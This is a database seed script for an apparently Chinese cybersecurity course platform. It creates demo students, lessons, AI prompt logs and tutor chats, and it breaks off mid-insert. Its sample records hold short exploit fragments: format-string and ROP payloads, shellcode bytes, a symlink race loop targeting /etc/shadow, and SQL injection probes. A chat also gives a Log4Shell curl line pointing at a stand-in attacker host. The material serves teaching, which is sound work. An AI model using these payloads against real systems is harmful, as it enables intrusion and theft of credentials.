import "dotenv/config";
import { getDb } from "../api/queries/connection";
import {
  users,
  knowledgeCategories,
  knowledgeAtoms,
  studyPacks,
  vulnDiscoveries,
  promptLogs,
  digitalChats,
  assessmentRecords,
  integrityChecks,
  learningAssessments,
  studyRecords,
  assignmentRecords,
  classroomMaterials,
} from "./schema";
import {
  sqlInjectionAnimation,
  xssAnimation,
  csrfAnimation,
  fileUploadAnimation,
  fuzzingAnimation,
  binaryVulnAnimation,
} from "./animations";

async function seed() {
  const db = getDb();
  console.log("🌱 Seeding database...");

  // ─────────────────────────────────────────────
  // 1. Users: 1 admin, 1 teacher, 6 students
  // ─────────────────────────────────────────────
  console.log("  → Creating users...");
  await db.insert(users).values([
    { id: 1, unionId: "demo-admin",   name: "张管理", role: "admin",    email: "admin@vuln.edu.cn",    studentId: "ADMIN001", className: "教师组" },
    { id: 2, unionId: "demo-teacher", name: "李教授", role: "teacher",  email: "liprof@vuln.edu.cn",   studentId: "T2024001", className: "教师组" },
    { id: 3, unionId: "demo-s1",      name: "王小明", role: "student",  email: "wangxm@vuln.edu.cn",   studentId: "20240101", className: "网安2401班" },
    { id: 4, unionId: "demo-s2",      name: "赵思远", role: "student",  email: "zhaosy@vuln.edu.cn",   studentId: "20240102", className: "网安2401班" },
    { id: 5, unionId: "demo-s3",      name: "陈雨桐", role: "student",  email: "chenyt@vuln.edu.cn",   studentId: "20240103", className: "网安2401班" },
    { id: 6, unionId: "demo-s4",      name: "刘子轩", role: "student",  email: "liuzx@vuln.edu.cn",    studentId: "20240104", className: "网安2402班" },
    { id: 7, unionId: "demo-s5",      name: "孙悦琪", role: "student",  email: "sunyq@vuln.edu.cn",    studentId: "20240201", className: "网安2402班" },
    { id: 8, unionId: "demo-s6",      name: "周天宇", role: "student",  email: "zhouty@vuln.edu.cn",   studentId: "20240202", className: "网安2402班" },
  ]);

  // ─────────────────────────────────────────────
  // 2. Knowledge categories
  // ─────────────────────────────────────────────
  console.log("  → Creating knowledge categories...");
  await db.insert(knowledgeCategories).values([
    { id: 1, name: "Web安全基础",   description: "OWASP Top 10 及常见 Web 漏洞原理", order: 1 },
    { id: 2, name: "漏洞挖掘技术", description: "Fuzzing、代码审计、二进制分析等技术", order: 2 },
    { id: 3, name: "漏洞利用与防护", description: "PoC 编写、补丁分析与防御方案", order: 3 },
    { id: 4, name: "AI辅助安全",   description: "使用大模型辅助漏洞发现与代码审计", order: 4 },
  ]);

  // ─────────────────────────────────────────────
  // 3. Knowledge atoms (12 atoms)
  // ─────────────────────────────────────────────
  console.log("  → Creating knowledge atoms...");
  await db.insert(knowledgeAtoms).values([
    { id: 1,  categoryId: 1, title: "SQL注入原理",            content: "SQL注入是通过在应用程序的输入中插入恶意SQL代码，使后端数据库执行非授权操作。常见类型包括联合查询注入、盲注、报错注入等。防御核心：参数化查询、ORM白名单。", promptTemplate: "请分析以下代码是否存在SQL注入漏洞，并给出修复建议：\n\`\`\`{code}\`\`\`", difficulty: "easy",   tags: ["SQL注入","数据库","OWASP"],         estimatedTime: 15, order: 1, isPublished: true, animationHtml: sqlInjectionAnimation },
    { id: 2,  categoryId: 1, title: "XSS跨站脚本攻击",        content: "XSS攻击通过在网页中注入恶意脚本，当其他用户浏览该页面时脚本被执行。分为存储型、反射型、DOM型三种。防御：输入过滤 + 输出编码 + CSP。", promptTemplate: "请判断以下场景属于哪种XSS类型，并给出防御代码：\n{scenario}", difficulty: "medium", tags: ["XSS","浏览器","脚本注入"],       estimatedTime: 20, order: 2, isPublished: true, animationHtml: xssAnimation },
    { id: 3,  categoryId: 1, title: "CSRF跨站请求伪造",        content: "CSRF利用用户已登录的身份，在用户不知情的情况下发起恶意请求。防御方案：SameSite Cookie、CSRF Token、Referer检查。", promptTemplate: "请分析以下请求是否可能被CSRF攻击利用，并说明防御方案：\n{request}", difficulty: "medium", tags: ["CSRF","Cookie","安全头"],           estimatedTime: 20, order: 3, isPublished: true, animationHtml: csrfAnimation },
    { id: 4,  categoryId: 1, title: "文件上传漏洞",            content: "文件上传漏洞是指应用未对用户上传文件进行严格校验，导致攻击者可上传WebShell或恶意文件。校验维度：扩展名、MIME类型、文件头、内容检测。", promptTemplate: "请检查以下文件上传代码的安全问题，并给出加固方案：\n\`\`\`{code}\`\`\`", difficulty: "medium", tags: ["文件上传","WebShell","MIME"],       estimatedTime: 25, order: 4, isPublished: true, animationHtml: fileUploadAnimation },
    { id: 5,  categoryId: 2, title: "Fuzzing基础",              content: "模糊测试（Fuzzing）通过向目标程序输入大量随机/变异数据来发现崩溃和异常。分为黑盒Fuzz、灰盒Fuzz（AFL++）、白盒Fuzz。关键指标：覆盖率、崩溃率。", promptTemplate: "请针对以下接口设计Fuzzing测试用例，包含边界值和异常输入：\n{api_spec}", difficulty: "hard",   tags: ["Fuzzing","AFL","模糊测试"],       estimatedTime: 35, order: 1, isPublished: true, animationHtml: fuzzingAnimation },
    { id: 6,  categoryId: 2, title: "代码审计入门",            content: "代码审计是通读源代码寻找安全漏洞的过程。重点关注：用户输入处理、鉴权逻辑、加密实现、文件操作。工具辅助：Semgrep、CodeQL。", promptTemplate: "请对以下Python/PHP代码进行安全审计，找出潜在漏洞：\n\`\`\`{code}\`\`\`", difficulty: "hard",  tags: ["代码审计","Semgrep","CodeQL"],     estimatedTime: 30, order: 2, isPublished: true },
    { id: 7,  categoryId: 2, title: "二进制漏洞分析",          content: "二进制分析包括静态分析（IDA Pro、Ghidra）和动态分析（GDB、Frida）。重点关注：缓冲区溢出、格式化字符串、Use-After-Free等内存安全问题。", promptTemplate: "请分析以下汇编代码片段，识别可能的漏洞类型：\n\`\`\`{asm}\`\`\`", difficulty: "hard",  tags: ["二进制","IDA","Ghidra","溢出"],     estimatedTime: 40, order: 3, isPublished: true, animationHtml: binaryVulnAnimation },
    { id: 8,  categoryId: 3, title: "PoC编写规范",              content: "PoC（Proof of Concept）是验证漏洞存在的最小可复现代码。编写原则：最小化、可复现、无破坏性。包含：漏洞描述、影响版本、复现步骤、利用代码。", promptTemplate: "请为以下漏洞编写一个最小可复现的PoC：\n漏洞类型：{type}\n影响组件：{component}", difficulty: "medium", tags: ["PoC","复现","漏洞验证"],             estimatedTime: 20, order: 1, isPublished: true },
    { id: 9,  categoryId: 3, title: "漏洞报告撰写",            content: "高质量漏洞报告包含：标题、CVSS评分、漏洞描述、影响范围、复现步骤、修复建议、时间线。好的报告能加速漏洞被修复。", promptTemplate: "请根据以下信息生成一份标准的漏洞报告：\n{vuln_info}", difficulty: "easy",   tags: ["漏洞报告","CVSS","CVE"],             estimatedTime: 15, order: 2, isPublished: true },
    { id: 10, categoryId: 4, title: "AI辅助代码审计",          content: "使用大模型（Kimi/DeepSeek）辅助代码审计：将代码片段输入AI，让其识别潜在漏洞。关键技巧：明确上下文、分模块审计、交叉验证AI结果。", promptTemplate: "请使用DeepSeek对以下代码进行安全审计，重点关注{focus_area}：\n\`\`\`{code}\`\`\`", difficulty: "easy",   tags: ["AI","代码审计","辅助分析"],         estimatedTime: 15, order: 1, isPublished: true },
    { id: 11, categoryId: 4, title: "提示词工程与安全",        content: "面向安全的提示词设计：角色设定（安全专家）、上下文注入（CVE背景）、输出格式（漏洞报告模板）。避免：模糊指令、过宽范围、忽略幻觉。", promptTemplate: "请为以下安全分析任务设计一个高质量的提示词：\n任务：{task}", difficulty: "easy",   tags: ["提示词","Prompt","AI安全"],         estimatedTime: 15, order: 2, isPublished: true },
    { id: 12, categoryId: 4, title: "AI辅助漏洞挖掘实战",      content: "结合AI进行漏洞挖掘的完整工作流：信息收集 → AI分析 → 人工验证 → PoC编写 → 报告提交。AI的角色是加速而非替代。", promptTemplate: "请帮我设计一个使用AI辅助挖掘{target_type}漏洞的完整工作流。", difficulty: "hard",  tags: ["AI","漏洞挖掘","工作流"],             estimatedTime: 35, order: 3, isPublished: true },
  ]);

  // ─────────────────────────────────────────────
  // 4. Study packs
  // ─────────────────────────────────────────────
  console.log("  → Creating study packs...");
  await db.insert(studyPacks).values([
    { id: 1, title: "Web安全入门自学包",     description: "涵盖OWASP Top 10核心漏洞，适合零基础学生",              atomIds: [1, 2, 3, 4],       difficulty: "easy",   isPublished: true, downloadCount: 42, createdBy: 2 },
    { id: 2, title: "漏洞挖掘进阶自学包",   description: "Fuzzing + 代码审计 + 二进制分析，进阶必备",          atomIds: [5, 6, 7],         difficulty: "hard",   isPublished: true, downloadCount: 28, createdBy: 2 },
    { id: 3, title: "AI安全工程师自学包",   description: "AI辅助代码审计、提示词工程、AI辅助挖掘实战", atomIds: [10, 11, 12, 8, 9], difficulty: "medium", isPublished: true, downloadCount: 56, createdBy: 2 },
  ]);

  // ─────────────────────────────────────────────
  // 5. Vuln discoveries (students)
  // ─────────────────────────────────────────────
  console.log("  → Creating vuln discoveries...");
  await db.insert(vulnDiscoveries).values([
    // 王小明 - 3 vulns (binary basics)
    { id: 1, studentId: 3, title: "栈缓冲区溢出导致RCE",             cveId: null,                vulnType: "栈溢出",     severity: "critical", description: "某CTF二进制程序中的greeting函数使用strcpy拷贝用户输入到64字节栈缓冲区，无长度检查，可覆盖返回地址执行Shellcode",              exploitCode: "python3 exploit.py --offset 72 --ret 0x7fffffffe000 --shellcode '\\x48\\x31\\xff\\x57...'", proofOfConcept: "覆盖返回地址到栈上Shellcode，获得/bin/sh",                  status: "confirmed", score: 92, teacherComment: "偏移量计算准确，Shellcode位置选择合理",                    createdAt: new Date("2025-12-01T10:00:00") },
    { id: 2, studentId: 3, title: "格式化字符串泄露栈地址",            cveId: "CVE-2025-XXXX",     vulnType: "格式化字符串", severity: "high",     description: "日志输出函数直接将用户输入作为format参数传给printf，可读取栈上任意数据，泄露关键地址和Canary值",              exploitCode: "%p%p%p%p%p%p%p%n",                                                                    proofOfConcept: "输入%p序列泄露栈上8个地址，第6个是栈地址",             status: "confirmed", score: 85, teacherComment: "利用链清晰，信息泄露到控制流劫持思路完整",               createdAt: new Date("2025-12-15T14:30:00") },
    { id: 3, studentId: 3, title: "整数溢出导致堆越界",                cveId: null,                vulnType: "整数溢出",     severity: "medium",  description: "内存分配函数中用户输入size乘以sizeof后发生整数溢出，导致实际分配内存小于预期，后续写入造成堆越界",              exploitCode: "size = 0x40000000 // 溢出后实际分配0字节",                                            proofOfConcept: "输入超大size触发溢出，后续写操作破坏堆元数据",         status: "reviewing", score: null, teacherComment: null,                                                   createdAt: new Date("2026-01-10T09:15:00") },

    // 赵思远 - 4 vulns (advanced binary)
    { id: 4, studentId: 4, title: "堆Use-After-Free利用",               cveId: null,                vulnType: "UAF",        severity: "critical", description: "程序释放堆块后未清空指针，后续代码通过该指针修改已释放堆块的fd指针，指向__free_hook，实现任意地址写",        exploitCode: "python3 uaf_poc.py --target '__free_hook' --value 'system'",                           proofOfConcept: "UAF修改fd指针到__free_hook，劫持free执行system",       status: "confirmed", score: 95, teacherComment: "优秀！对glibc堆管理机制理解深入",                        createdAt: new Date("2025-11-20T11:00:00") },
    { id: 5, studentId: 4, title: "ROP链构造绕过NX保护",                cveId: null,                vulnType: "ROP",        severity: "high",     description: "程序开启NX无栈执行权限，通过栈溢出泄露libc基址后，构造ROP链调用system('/bin/sh')",                             exploitCode: "payload = b'A'*72 + pop_rdi + bin_sh + system_plt",                                     proofOfConcept: "ROP链：pop_rdi → /bin/sh地址 → system@plt，成功getshell", status: "confirmed", score: 88, teacherComment: "思路很好，Gadget选择合理",                              createdAt: new Date("2025-12-05T16:20:00") },
    { id: 6, studentId: 4, title: "类型混淆导致越界读写",               cveId: null,                vulnType: "类型混淆",     severity: "high",     description: "C++程序中基类指针实际指向派生类对象，通过类型转换后访问派生类特有字段，导致越界读写虚表指针",                  exploitCode: "Derived* d = static_cast<Derived*>(base_ptr); d->priv_field = target_addr;",            proofOfConcept: "类型混淆后覆盖虚表指针，劫持控制流到自定义代码",      status: "confirmed", score: 90, teacherComment: "危害评估到位，对C++对象模型理解深刻",                  createdAt: new Date("2026-01-02T08:40:00") },
    { id: 7, studentId: 4, title: "反调试绕过与动态分析",               cveId: null,                vulnType: "反调试",     severity: "medium",  description: "CTF程序使用ptrace自调试检测，通过双进程调试和LD_PRELOAD Hook绕过ptrace检测，成功附加GDB进行动态分析",       exploitCode: "LD_PRELOAD=./fake_ptrace.so ./target",                                                  proofOfConcept: "Hook ptrace返回值，欺骗程序认为未被调试",             status: "submitted", score: null, teacherComment: null,                                                   createdAt: new Date("2026-02-10T13:00:00") },

    // 陈雨桐 - 2 vulns
    { id: 8, studentId: 5, title: "堆溢出覆盖函数指针",                  cveId: null,                vulnType: "堆溢出",     severity: "critical", description: "程序在堆上分配结构体存储函数指针，后续堆操作溢出覆盖该函数指针，执行任意代码",                                 exploitCode: "malloc(64); memcpy(buf, payload, 128); // 覆盖相邻堆块的函数指针",                     proofOfConcept: "覆盖函数指针后，程序调用该指针时执行Shellcode",        status: "confirmed", score: 87, teacherComment: "危害描述准确，对堆布局分析到位",                        createdAt: new Date("2025-12-20T10:00:00") },
    { id: 9, studentId: 5, title: "竞态条件导致权限提升",                cveId: null,                vulnType: "竞态条件",     severity: "low",      description: "setuid程序在检查文件权限和打开文件之间存在TOCTOU窗口，通过符号链接竞争将目标文件替换为/etc/shadow",            exploitCode: "while true; do ln -f /tmp/fake /tmp/target; ln -f /etc/shadow /tmp/target; done",        proofOfConcept: "在权限检查和open之间竞争替换符号链接，读取shadow",    status: "confirmed", score: 70, teacherComment: "低危但分析清晰，竞态窗口计算准确",                     createdAt: new Date("2026-01-15T14:00:00") },

    // 刘子轩 - 3 vulns
    { id: 10, studentId: 6, title: "Double-Free堆元数据破坏",            cveId: "CVE-2026-YYYY",    vulnType: "Double-Free", severity: "critical", description: "程序对同一堆块连续释放两次，利用glibc的fastbin机制，通过控制fd指针实现任意地址分配，最终改写__malloc_hook", exploitCode: "free(ptr); free(ptr); malloc(64); // 控制fd指针",                                     proofOfConcept: "Double-Free后控制fastbin fd，分配任意地址到__malloc_hook", status: "confirmed", score: 96, teacherComment: "重大发现！对堆分配器理解极深",                         createdAt: new Date("2025-11-10T09:00:00") },
    { id: 11, studentId: 6, title: "内核模块空指针解引用",               cveId: null,                vulnType: "空指针",     severity: "medium",  description: "加载的内核模块在ioctl处理中未验证用户传入的指针，直接解引用，导致内核崩溃或提权",                            exploitCode: "ioctl(fd, CMD, 0); // 传入NULL指针触发空指针解引用",                                  proofOfConcept: "通过mmap到0地址放置提权代码，配合空指针解引用提权",   status: "confirmed", score: 75, teacherComment: "漏洞真实存在，内核分析能力扎实",                        createdAt: new Date("2026-01-20T11:30:00") },
    { id: 12, studentId: 6, title: "内存泄漏导致ASLR绕过",               cveId: null,                vulnType: "信息泄露",     severity: "high",     description: "程序的错误处理路径未释放分配的内存，且泄露的内存中包含libc地址信息，通过多次触发稳定泄露地址实现ASLR绕过", exploitCode: "for _ in range(100): trigger_leak() // 累积泄露地址",                                 proofOfConcept: "泄露地址后计算libc基址，配合ROP完成利用",              status: "reviewing", score: null, teacherComment: null,                                                   createdAt: new Date("2026-03-01T15:00:00") },

    // 孙悦琪 - 2 vulns
    { id: 13, studentId: 7, title: "位置无关Shellcode开发",               cveId: null,                vulnType: "Shellcode",    severity: "high",     description: "在栈溢出利用中开发位置无关代码（PIC），通过栈上寄存器传参调用execve('/bin/sh')，无需硬编码地址",               exploitCode: "\\x48\\x31\\xd2\\x48\\xbb\\x2f\\x62\\x69\\x6e\\x2f\\x73\\x68\\x48...",                    proofOfConcept: "PIC Shellcode在任意地址执行，成功getshell",             status: "confirmed", score: 82, teacherComment: "逻辑漏洞发现能力强，Shellcode编写规范",                 createdAt: new Date("2025-12-28T10:30:00") },
    { id: 14, studentId: 7, title: "Stack Canary绕过尝试",               cveId: null,                vulnType: "栈溢出",     severity: "low",      description: "尝试通过格式化字符串泄露Canary值，然后构造完整ROP链覆盖返回地址同时保留正确Canary值",                        exploitCode: "%11$lx // 泄露第11个参数即Canary值",                                                   proofOfConcept: "泄露Canary后构造完整payload：填充+Canary+ROP",          status: "rejected",  score: 55, teacherComment: "该程序无Canary保护，分析前提有误",                     createdAt: new Date("2026-02-15T16:00:00") },

    // 周天宇 - 2 vulns
    { id: 15, studentId: 8, title: "UPX脱壳后逆向分析",                   cveId: null,                vulnType: "逆向工程",     severity: "high",     description: "UPX加壳的恶意样本通过upx -d脱壳后，使用IDA Pro分析其C2通信逻辑，发现硬编码的域名和DGA算法",                 exploitCode: "upx -d malware.bin && ida64 malware_unpacked",                                        proofOfConcept: "脱壳后定位到C2通信函数，提取硬编码域名和通信协议",      status: "confirmed", score: 89, teacherComment: "利用完整，逆向分析流程规范",                            createdAt: new Date("2026-01-05T10:00:00") },
    { id: 16, studentId: 8, title: "格式化字符串任意地址写",              cveId: null,                vulnType: "格式化字符串", severity: "critical", description: "利用%n格式说明符将已输出字符数写入任意地址，通过控制输出长度改写GOT表中printf为system地址，劫持控制流",    exploitCode: "%c%c%c...%n // 控制输出长度后通过%n写入目标地址",                                      proofOfConcept: "改写GOT[printf] → system，后续调用printf('/bin/sh')执行", status: "confirmed", score: 91, teacherComment: "攻击手法经典，对ELF格式理解深入",                     createdAt: new Date("2026-02-01T14:00:00") },
  ]);

  // ─────────────────────────────────────────────
  // 6. Prompt logs
  // ─────────────────────────────────────────────
  console.log("  → Creating prompt logs...");
  await db.insert(promptLogs).values([
    { studentId: 3, vulnDiscoveryId: 1,  modelName: "deepseek", promptContent: "请分析这个二进制程序的栈溢出漏洞，如何计算返回地址的偏移量？\n```c\nvoid greet(char *name) { char buf[64]; strcpy(buf, name); }\n```", responseContent: "偏移量计算：buf(64) + 保存的EBP(8) = 72字节到返回地址。建议用cyclic pattern确定精确偏移...", tokensUsed: 850,  isSuccess: true,  createdAt: new Date("2025-12-01T09:30:00") },
    { studentId: 3, vulnDiscoveryId: 2,  modelName: "kimi",     promptContent: "这个printf(user_input)的格式化字符串漏洞，如何一步步泄露栈上的Canary值？", responseContent: "步骤：1.输入%p序列测试可读取的栈深度 2.找到Canary的位置（通常在高地址）3.用%llx定点泄露...", tokensUsed: 620,  isSuccess: true,  createdAt: new Date("2025-12-15T13:00:00") },
    { studentId: 4, vulnDiscoveryId: 4,  modelName: "deepseek", promptContent: "在glibc 2.31中，Use-After-Free如何修改fd指针来攻击__free_hook？", responseContent: "关键步骤：1.UAF后分配相同大小堆块控制fd 2.让fd指向__free_hook附近地址 3.再次分配获得该地址 4.写入system地址...", tokensUsed: 1200, isSuccess: true,  createdAt: new Date("2025-11-20T10:00:00") },
    { studentId: 4, vulnDiscoveryId: 5,  modelName: "gpt",      promptContent: "开启NX后无法执行栈上Shellcode，ROP链中如何找到pop_rdi和/bin/sh字符串的地址？", responseContent: "找pop_rdi：ROPgadget --binary target | grep 'pop rdi'。找/bin/sh：strings -t x /lib/libc.so.6 | grep '/bin/sh'...", tokensUsed: 980,  isSuccess: true,  createdAt: new Date("2025-12-05T15:00:00") },
    { studentId: 4, vulnDiscoveryId: 6,  modelName: "kimi",     promptContent: "C++类型混淆漏洞中，虚表指针被覆盖后如何劫持控制流？", responseContent: "虚表指针在对象头8字节。覆盖后，任何虚函数调用都会从伪造的虚表取地址。可指向one_gadget或栈上的ROP链...", tokensUsed: 750,  isSuccess: true,  createdAt: new Date("2026-01-02T08:00:00") },
    { studentId: 5, vulnDiscoveryId: 8,  modelName: "deepseek", promptContent: "堆溢出如何精准覆盖相邻堆块中的函数指针？需要控制哪些堆布局因素？", responseContent: "关键因素：1.堆块大小控制（通过输入长度）2.内存对齐（0x10对齐）3.前置堆块填充。利用unsorted bin或fastbin控制相邻关系...", tokensUsed: 1100, isSuccess: true,  createdAt: new Date("2025-12-20T09:00:00") },
    { studentId: 6, vulnDiscoveryId: 10, modelName: "kimi",     promptContent: "Double-Free和Use-After-Free在利用方式上有什么区别？fastbin和tcache的攻击方式一样吗？", responseContent: "区别：Double-Free是同一块释放两次，利用分配器重连；UAF是释放后继续使用。fastbin通过fd指针攻击，tcache通过next指针攻击，2.26+ tcache利用更简单...", tokensUsed: 900,  isSuccess: true,  createdAt: new Date("2025-11-10T08:30:00") },
    { studentId: 7, vulnDiscoveryId: 13, modelName: "deepseek", promptContent: "位置无关的x64 Shellcode中，如何不使用0x00字节调用execve('/bin/sh')？", responseContent: "技巧：1.用xor清零寄存器代替mov $0 2.用push/pop构造字符串地址 3.用syscall代替int 0x80。示例：xor rsi,rsi; mov al,59; syscall...", tokensUsed: 680,  isSuccess: true,  createdAt: new Date("2025-12-28T09:30:00") },
    { studentId: 8, vulnDiscoveryId: 15, modelName: "gpt",      promptContent: "UPX脱壳后的恶意软件，IDA中如何快速定位C2通信的关键函数？", responseContent: "方法：1.搜索字符串引用（域名、URL、User-Agent）2.交叉引用到调用函数 3.分析socket/connect/send函数的使用位置...", tokensUsed: 820,  isSuccess: true,  createdAt: new Date("2026-01-05T09:00:00") },
    { studentId: 8, vulnDiscoveryId: 16, modelName: "kimi",     promptContent: "格式化字符串的%n写入如何精确控制写入的值？如何计算需要输出多少字符？", responseContent: "技巧：用%Nc输出N个字符，然后%n写入。需要分段写入（如先写低16位再写高16位）。用%hn写入2字节，%hhn写入1字节更精确...", tokensUsed: 760,  isSuccess: true,  createdAt: new Date("2026-02-01T13:00:00") },
    // some failed ones for realism
    { studentId: 3, modelName: "deepseek", promptContent: "帮我写一个通用的Linux提权Exploit，能获取任何服务器的root权限", responseContent: null, tokensUsed: 0, isSuccess: false, errorMessage: "模型拒绝回答：违反安全伦理，不提供通用攻击代码", createdAt: new Date("2025-12-10T11:00:00") },
    { studentId: 6, modelName: "gpt",      promptContent: "请提供CVE-2024-XXXX内核漏洞的完整PoC和利用代码", responseContent: null, tokensUsed: 0, isSuccess: false, errorMessage: "模型拒绝回答：不提供未公开漏洞的攻击代码", createdAt: new Date("2026-01-18T10:00:00") },
  ]);

  // ─────────────────────────────────────────────
  // 7. Study records
  // ─────────────────────────────────────────────
  console.log("  → Creating study records...");
  await db.insert(studyRecords).values([
    { studentId: 3, atomId: 1,  status: "completed",   progress: 100 },
    { studentId: 3, atomId: 2,  status: "completed",   progress: 100 },
    { studentId: 3, atomId: 5,  status: "in_progress", progress: 60  },
    { studentId: 3, atomId: 10, status: "in_progress", progress: 40  },
    { studentId: 4, atomId: 1,  status: "completed",   progress: 100 },
    { studentId: 4, atomId: 3,  status: "completed",   progress: 100 },
    { studentId: 4, atomId: 4,  status: "completed",   progress: 100 },
    { studentId: 4, atomId: 6,  status: "completed",   progress: 100 },
    { studentId: 4, atomId: 8,  status: "in_progress", progress: 70  },
    { studentId: 5, atomId: 1,  status: "completed",   progress: 100 },
    { studentId: 5, atomId: 2,  status: "in_progress", progress: 50  },
    { studentId: 6, atomId: 5,  status: "completed",   progress: 100 },
    { studentId: 6, atomId: 7,  status: "completed",   progress: 100 },
    { studentId: 6, atomId: 12, status: "in_progress", progress: 30  },
    { studentId: 7, atomId: 1,  status: "completed",   progress: 100 },
    { studentId: 7, atomId: 11, status: "in_progress", progress: 45  },
    { studentId: 8, atomId: 3,  status: "completed",   progress: 100 },
    { studentId: 8, atomId: 8,  status: "in_progress", progress: 55  },
  ]);

  // ─────────────────────────────────────────────
  // 8. Digital chats (sessions + messages)
  // ─────────────────────────────────────────────
  console.log("  → Creating digital chat sessions...");
  await db.insert(digitalChats).values([
    {
      id: 1, studentId: 3, sessionType: "qa", title: "SQL注入答疑", materialId: null, isActive: true,
      messages: [
        { role: "assistant", content: "你好！我是你的数字学员小安，今天想学习什么网络安全知识？", timestamp: "2026-01-10T09:00:00Z" },
        { role: "user",      content: "请问SQL注入和命令注入有什么区别？", timestamp: "2026-01-10T09:01:00Z" },
        { role: "assistant", content: "很好的问题！\n\n**SQL注入**是针对数据库的攻击：攻击者通过输入恶意SQL语句，让数据库执行非授权操作（如读取数据、绕过认证）。\n\n**命令注入**是针对操作系统的攻击：攻击者通过输入系统命令，让服务器执行任意命令（如读取文件、反弹Shell）。\n\n关键区别：\n- 影响层面：数据库 vs 操作系统\n- 危害程度：命令注入通常更严重\n- 防御方式：参数化查询 vs 输入白名单+沙箱", timestamp: "2026-01-10T09:01:30Z" },
        { role: "user",      content: "那盲注是什么？怎么判断是否存在盲注？", timestamp: "2026-01-10T09:03:00Z" },
        { role: "assistant", content: "**盲注**是指页面上没有回显数据，但可以通过间接方式判断注入是否成功。\n\n两种主要类型：\n1. **布尔盲注**：页面正常/异常来判断条件真假\n2. **时间盲注**：通过响应延迟来判断（如 SLEEP(5)）\n\n判断方法：\n- 输入 `' AND 1=1--` 和 `' AND 1=2--`\n- 如果两次响应不同，则可能存在盲注\n- 也可以输入 `';WAITFOR DELAY '0:0:5'--` 看是否延迟5秒响应", timestamp: "2026-01-10T09:03:30Z" },
      ],
      context: { topic: "SQL注入基础", studentLevel: "intermediate" },
      createdAt: new Date("2026-01-10T09:00:00"),
    },
    {
      id: 2, studentId: 3, sessionType: "flip_case", title: "翻车案例：错误的XSS修复", materialId: null, isActive: true,
      messages: [
        { role: "assistant", content: "🚗 翻车案例模式开启！\n\n今天我来扮演一个\"粗心开发者\"，下面是一段修复XSS漏洞的代码，里面藏着错误，请你来找茬！\n\n```javascript\n// 修复XSS漏洞的代码\nfunction renderComment(userInput) {\n  // 过滤<script>标签\n  let safe = userInput.replace(/<script>/g, '');\n  document.getElementById('comment').innerHTML = safe;\n}\n```\n\n请问：这段代码有什么问题？攻击者如何绕过？", timestamp: "2026-01-12T14:00:00Z" },
        { role: "user",      content: "只过滤了<script>标签，但还有很多其他XSS方式！", timestamp: "2026-01-12T14:02:00Z" },
        { role: "assistant", content: "✅ 答对了一半！\n\n你发现了黑名单过滤不完整的问题。攻击者可以用：\n- `<img onerror=...>`\n- `<svg onload=...>`\n- `<ScRiPt>`（大小写绕过，如果过滤不区分大小写）\n\n但还有一个更根本的问题：使用了 `innerHTML`！即使过滤了标签，HTML实体仍然可以造成问题。\n\n正确修复应该是什么？", timestamp: "2026-01-12T14:02:30Z" },
      ],
      context: { topic: "XSS防御", mode: "flip_case" },
      createdAt: new Date("2026-01-12T14:00:00"),
    },
    {
      id: 3, studentId: 4, sessionType: "assignment", title: "Web安全作业", materialId: null, isActive: false,
      messages: [
        { role: "assistant", content: "📝 作业生成完成！\n\n**《Web安全基础》单元作业**\n\n**题目1**（20分）：解释OWASP Top 10中注入漏洞的原理，并给出一个实际案例。\n\n**题目2**（30分）：分析以下代码的安全问题，给出修复方案：\n```php\n$id = $_GET['id'];\n$result = mysql_query(\"SELECT * FROM products WHERE id=$id\");\n```\n\n**题目3**（50分）：针对一个你熟悉的Web应用，编写一份完整的漏洞报告（可虚构场景）。", timestamp: "2026-01-08T10:00:00Z" },
      ],
      context: { topic: "Web安全作业", assignmentId: 1 },
      createdAt: new Date("2026-01-08T10:00:00"),
    },
    {
      id: 4, studentId: 6, sessionType: "case_study", title: "Log4Shell案例分析", materialId: null, isActive: true,
      messages: [
        { role: "assistant", content: "📚 今天我们来分析 CVE-2021-44228（Log4Shell）。\n\n**背景**：Apache Log4j2 的 JNDI 查找功能存在远程代码执行漏洞。\n\n**漏洞原理**：\nLog4j2 在记录日志时，会对 `${jndi:ldap://...}` 这样的表达式进行JNDI查找，攻击者可以控制JNDI服务器返回恶意类。\n\n请思考：如果你是攻击者，如何构造一个PoC来验证这个漏洞？", timestamp: "2026-02-05T09:00:00Z" },
        { role: "user",      content: "应该在HTTP请求的User-Agent头中注入payload", timestamp: "2026-02-05T09:05:00Z" },
        { role: "assistant", content: "✅ 思路正确！\n\n完整PoC：\n```\ncurl -H 'User-Agent: ${jndi:ldap://attacker.com/exploit}' http://target/\n```\n\n选择User-Agent是因为：大多数Web应用会记录UA到日志，且通常不做过滤。\n\n这个漏洞影响范围极广（CVSS 10.0），因为Log4j2被无数Java项目依赖。\n\n思考题：作为防御方，除了升级Log4j版本，还有哪些临时缓解措施？", timestamp: "2026-02-05T09:05:30Z" },
      ],
      context: { topic: "CVE案例分析", caseName: "Log4Shell" },
      createdAt: new Date("2026-02-05T09:00:00"),
    },
  ]);

  // ─────────────────────────────────────────────
  // 9. Learning assessments (auto-calculated)
  // ─────────────────────────────────────────────
  console.log("  → Creating learning assessments...");
  await db.insert(learningAssessments).values([
    { studentId: 3, vulnCount: 3, avgExploitCompleteness: 66.7, avgPromptQuality: 80,   learningSpeed: 75, overallScore: 72, level: "advanced",     assessmentData: { confirmedVulns: 2, totalLogs: 4, successLogs: 3 } },
    { studentId: 4, vulnCount: 4, avgExploitCompleteness: 75,   avgPromptQuality: 100,  learningSpeed: 90, overallScore: 88, level: "expert",       assessmentData: { confirmedVulns: 3, totalLogs: 3, successLogs: 3 } },
    { studentId: 5, vulnCount: 2, avgExploitCompleteness: 50,   avgPromptQuality: 100,  learningSpeed: 70, overallScore: 58, level: "intermediate", assessmentData: { confirmedVulns: 2, totalLogs: 1, successLogs: 1 } },
    { studentId: 6, vulnCount: 3, avgExploitCompleteness: 66.7, avgPromptQuality: 50,   learningSpeed: 65, overallScore: 68, level: "advanced",     assessmentData: { confirmedVulns: 2, totalLogs: 3, successLogs: 1 } },
    { studentId: 7, vulnCount: 2, avgExploitCompleteness: 50,   avgPromptQuality: 100,  learningSpeed: 60, overallScore: 52, level: "intermediate", assessmentData: { confirmedVulns: 1, totalLogs: 1, successLogs: 1 } },
    { studentId: 8, vulnCount: 2, avgExploitCompleteness: 100,  avgPromptQuality: 100,  learningSpeed: 85, overallScore: 82, level: "expert",       assessmentData: { confirmedVulns: 2, totalLogs: 2, successLogs: 2 } },
  ]);

  // ─────────────────────────────────────────────
  // 10. Assessment records (six-dimension)
  // ─────────────────────────────────────────────
  console.log("  → Creating six-dimension assessment records...");
  await db.insert(assessmentRecords).values([
